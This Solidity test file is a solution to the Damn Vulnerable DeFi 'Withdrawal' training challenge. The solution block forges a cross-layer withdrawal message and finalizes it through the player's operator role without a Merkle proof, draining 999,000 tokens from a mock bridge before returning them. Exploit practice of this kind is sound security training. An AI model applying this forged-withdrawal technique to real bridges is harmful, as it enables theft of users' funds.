// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {L1Gateway} from "../../src/withdrawal/L1Gateway.sol";
import {L1Forwarder} from "../../src/withdrawal/L1Forwarder.sol";
import {L2MessageStore} from "../../src/withdrawal/L2MessageStore.sol";
import {L2Handler} from "../../src/withdrawal/L2Handler.sol";
import {TokenBridge} from "../../src/withdrawal/TokenBridge.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {Merkle} from "murky/Merkle.sol";

contract WithdrawalChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");

    // Mock addresses of the bridge's L2 components
    address l2MessageStore = makeAddr("l2MessageStore");
    address l2TokenBridge = makeAddr("l2TokenBridge");
    address l2Handler = makeAddr("l2Handler");

    uint256 constant START_TIMESTAMP = 1718786915;
    uint256 constant INITIAL_BRIDGE_TOKEN_AMOUNT = 1_000_000e18;
    uint256 constant WITHDRAWALS_AMOUNT = 4;
    bytes32 constant WITHDRAWALS_ROOT = 0x4e0f53ae5c8d5bc5fd1a522b9f37edfd782d6f4c7d8e0df1391534c081233d9e;

    TokenBridge l1TokenBridge;
    DamnValuableToken token;
    L1Forwarder l1Forwarder;
    L1Gateway l1Gateway;

    struct L2MessageData {
        bytes32 id;
        uint256 nonce;
        address caller;
        address target;
        uint256 timestamp;
        bytes data;
    }

    struct L1ForwarderData {
        uint256 nonce;
        address l2sender;
        address target;
        bytes message;
    }

    struct WithdrawalDetails {
        address receiver;
        uint256 amount;
    }

    struct Log {
        bytes32[] topics;
        bytes data;
    }

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);

        // Start at some realistic timestamp
        vm.warp(START_TIMESTAMP);

        // Deploy token
        token = new DamnValuableToken();

        // Deploy and setup infra for message passing
        l1Gateway = new L1Gateway();
        l1Forwarder = new L1Forwarder(l1Gateway);
        l1Forwarder.setL2Handler(address(l2Handler));

        // Deploy token bridge on L1
        l1TokenBridge = new TokenBridge(token, l1Forwarder, l2TokenBridge);

        // Set bridge's token balance, manually updating the `totalDeposits` value (at slot 0)
        token.transfer(address(l1TokenBridge), INITIAL_BRIDGE_TOKEN_AMOUNT);
        vm.store(address(l1TokenBridge), 0, bytes32(INITIAL_BRIDGE_TOKEN_AMOUNT));

        // Set withdrawals root in L1 gateway
        l1Gateway.setRoot(WITHDRAWALS_ROOT);

        // Grant player the operator role
        l1Gateway.grantRoles(player, l1Gateway.OPERATOR_ROLE());

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(l1Forwarder.owner(), deployer);
        assertEq(address(l1Forwarder.gateway()), address(l1Gateway));

        assertEq(l1Gateway.owner(), deployer);
        assertEq(l1Gateway.rolesOf(player), l1Gateway.OPERATOR_ROLE());
        assertEq(l1Gateway.DELAY(), 7 days);
        assertEq(l1Gateway.root(), WITHDRAWALS_ROOT);

        assertEq(token.balanceOf(address(l1TokenBridge)), INITIAL_BRIDGE_TOKEN_AMOUNT);
        assertEq(l1TokenBridge.totalDeposits(), INITIAL_BRIDGE_TOKEN_AMOUNT);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_withdrawal() public checkSolvedByPlayer {
        console.log("test_withdrawal");
        (L2MessageData[] memory L2MessageStore, ) = printInfoFromJson();
        L2MessageData memory messageIndex0 = L2MessageStore[0];
        uint256 timestamp = messageIndex0.timestamp;



        //1.  make a malicious finalizeWithdrawal to get all the money to the player, because player have the operator role
        // // donot need to get MerkleProof because player is an operator

        //send player 999000000000000000000000 tokens
        //make the withdraw message
        bytes memory messageWithdraw = abi.encodeWithSelector(
            TokenBridge.executeTokenWithdrawal.selector,
            player,
            999000000000000000000000
        );

        bytes memory forwardMessage = abi.encodeWithSelector(
            L1Forwarder.forwardMessage.selector,
            0, // nonce can be any value, it is not checked for operators
            player, // msg.sender which called sendMessage
            address(l1TokenBridge), // target have to be l1TokenBridge, to call the executeTokenWithdrawal function
            messageWithdraw
        );

        vm.warp(timestamp + 8 days); // warp to after the delay

        l1Gateway.finalizeWithdrawal(
            1, // nonce can be any value, it is not checked for operators
            l2Handler, //l2sender have to be l2handler to pass the check in L1Forwarder.forwardMessage
            address(l1Forwarder), // target have to be l1Forwarder, 
            timestamp, // timestamp can be same like other transactions
            forwardMessage , 
            new bytes32[](0) // empty proof since player is an operator);
        );

        console.log("balance of L1TokenBridge after withdrawal:", token.balanceOf(address(l1TokenBridge)));
        console.log("balance of player after withdrawal:", token.balanceOf(player));

        // 2. finalize the other 4 withdrawals to satisfy the success conditions, since player is an operator, we can finalize them without proof
        for (uint256 i = 0; i < L2MessageStore.length; i++){
            successfinalizeWithdrawal(L2MessageStore[i]);
        }

        //3. return the money from player to the bridge, to satisfy the success conditions
        token.transfer(address(l1TokenBridge), token.balanceOf(player));
        _isSolved();
    }



    function decodeL2Log(Log memory rawLog) internal pure returns (L2MessageData memory) {
        (bytes32 id, uint256 timestamp, bytes memory data) = abi.decode(rawLog.data, (bytes32, uint256, bytes));

        return L2MessageData({
            id: id,
            nonce: uint256(rawLog.topics[1]),
            caller: address(uint160(uint256(rawLog.topics[2]))),
            target: address(uint160(uint256(rawLog.topics[3]))),
            timestamp: timestamp,
            data: data
        });
    }

    function getL1ForwarderData(bytes memory data) internal pure returns (L1ForwarderData memory) {
        bytes4 L1ForwarderSelector = bytes4(data);
        // forwardMessage(uint256,address,address,bytes)
        console.log("L1 Forwarder Selector:", vm.toString(L1ForwarderSelector));
        bytes memory payload = new bytes(data.length - 4);
        for (uint256 i = 0; i < payload.length; i++) {
            payload[i] = data[i + 4];
        }

        (uint256 n, address s, address t, bytes memory m) = abi.decode(payload, (uint256, address, address, bytes));

        return L1ForwarderData(n, s, t, m);
    }

    function getWithdrawalDetails(bytes memory message) internal pure returns (WithdrawalDetails memory) {
        bytes4 WithdrawalSelector = bytes4(message);
        //executeTokenWithdrawal(address,uint256)
        console.log("Withdrawal Message Selector:", vm.toString(WithdrawalSelector));
        bytes memory payload = new bytes(message.length - 4);
        for (uint256 i = 0; i < payload.length; i++) {
            payload[i] = message[i + 4];
        }

        (address r, uint256 a) = abi.decode(payload, (address, uint256));

        return WithdrawalDetails(r, a);
    }

    function printInfoFromJson() internal view returns (L2MessageData[] memory, WithdrawalDetails[] memory) {
        string memory json = vm.readFile("test/withdrawal/withdrawals.json");
        Log[] memory rawLogs = abi.decode(vm.parseJson(json), (Log[]));

        L2MessageData[] memory outsideMessages = new L2MessageData[](rawLogs.length);
        WithdrawalDetails[] memory withdrawals = new WithdrawalDetails[](rawLogs.length);

        for (uint256 i = 0; i < rawLogs.length; i++) {
            // get the outside message data from the logs (the one stored in L2MessageStore)
            outsideMessages[i] = decodeL2Log(rawLogs[i]);

            // get the L1 forwarder data (the one encoded in the outside message)
            L1ForwarderData memory forward = getL1ForwarderData(outsideMessages[i].data);

            // get the final withdrawal details (the one encoded in the forward message)
            WithdrawalDetails memory withdrawal = getWithdrawalDetails(forward.message);

            withdrawals[i] = withdrawal;

            // --- process (print) ---
            console.log(">>> [INDEX", i, "]");
            console.log("Leaf ID (for Merkle):");
            console.logBytes32(outsideMessages[i].id);

            console.log("L2 Original Sender:", outsideMessages[i].caller);
            console.log("Final Receiver   :", withdrawal.receiver);
            console.log("Final Amount     :", withdrawal.amount);
            console.log("-----------------------------------------");
        }

        return (outsideMessages, withdrawals);
    }

    function successfinalizeWithdrawal(L2MessageData memory message) public {
         l1Gateway.finalizeWithdrawal(
            message.nonce,
            message.caller,
            message.target,
            message.timestamp,
            message.data,
            new bytes32[](0) // empty proof since player is an operator
        );

    }



//             Logs:
//   test_withdrawal
//   L1 Forwarder Selector: 0x01210a3800000000000000000000000000000000000000000000000000000000
//   Withdrawal Message Selector: 0x81191e5100000000000000000000000000000000000000000000000000000000
//   >>> [INDEX 0 ]
//   Leaf ID (for Merkle):
//   0xeaebef7f15fdaa66ecd4533eefea23a183ced29967ea67bc4219b0f1f8b0d3ba
//   L2 Original Sender: 0x328809Bc894f92807417D2dAD6b7C998c1aFdac6
//   Final Receiver   : 0x328809Bc894f92807417D2dAD6b7C998c1aFdac6
//   Final Amount     : 10000000000000000000
//   -----------------------------------------
//   L1 Forwarder Selector: 0x01210a3800000000000000000000000000000000000000000000000000000000
//   Withdrawal Message Selector: 0x81191e5100000000000000000000000000000000000000000000000000000000
//   >>> [INDEX 1 ]
//   Leaf ID (for Merkle):
//   0x0b130175aeb6130c81839d7ad4f580cd18931caf177793cd3bab95b8cbb8de60
//   L2 Original Sender: 0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e
//   Final Receiver   : 0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e
//   Final Amount     : 10000000000000000000
//   -----------------------------------------
//   L1 Forwarder Selector: 0x01210a3800000000000000000000000000000000000000000000000000000000
//   Withdrawal Message Selector: 0x81191e5100000000000000000000000000000000000000000000000000000000
//   >>> [INDEX 2 ]
//   Leaf ID (for Merkle):
//   0xbaee8dea6b24d327bc9fcd7ce867990427b9d6f48a92f4b331514ea688909015
//   L2 Original Sender: 0xea475d60c118d7058beF4bDd9c32bA51139a74e0
//   Final Receiver   : 0xea475d60c118d7058beF4bDd9c32bA51139a74e0
//   Final Amount     : 999000000000000000000000
//   -----------------------------------------
//   L1 Forwarder Selector: 0x01210a3800000000000000000000000000000000000000000000000000000000
//   Withdrawal Message Selector: 0x81191e5100000000000000000000000000000000000000000000000000000000
//   >>> [INDEX 3 ]
//   Leaf ID (for Merkle):
//   0x9a8dbccb6171dc54bfcff6471f4194716688619305b6ededc54108ec35b39b09
//   L2 Original Sender: 0x671d2ba5bF3C160A568Aae17dE26B51390d6BD5b
//   Final Receiver   : 0x671d2ba5bF3C160A568Aae17dE26B51390d6BD5b
//   Final Amount     : 10000000000000000000
//   -----------------------------------------

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Token bridge still holds most tokens
        assertLt(token.balanceOf(address(l1TokenBridge)), INITIAL_BRIDGE_TOKEN_AMOUNT);
        assertGt(token.balanceOf(address(l1TokenBridge)), INITIAL_BRIDGE_TOKEN_AMOUNT * 99e18 / 100e18);

        // Player doesn't have tokens
        assertEq(token.balanceOf(player), 0);

        // All withdrawals in the given set (including the suspicious one) must have been marked as processed and finalized in the L1 gateway
        assertGe(l1Gateway.counter(), WITHDRAWALS_AMOUNT, "Not enough finalized withdrawals");
        assertTrue(
            l1Gateway.finalizedWithdrawals(hex"eaebef7f15fdaa66ecd4533eefea23a183ced29967ea67bc4219b0f1f8b0d3ba"),
            "First withdrawal not finalized"
        );
        assertTrue(
            l1Gateway.finalizedWithdrawals(hex"0b130175aeb6130c81839d7ad4f580cd18931caf177793cd3bab95b8cbb8de60"),
            "Second withdrawal not finalized"
        );
        assertTrue(
            l1Gateway.finalizedWithdrawals(hex"baee8dea6b24d327bc9fcd7ce867990427b9d6f48a92f4b331514ea688909015"),
            "Third withdrawal not finalized"
        );
        assertTrue(
            l1Gateway.finalizedWithdrawals(hex"9a8dbccb6171dc54bfcff6471f4194716688619305b6ededc54108ec35b39b09"),
            "Fourth withdrawal not finalized"
        );
    }
}
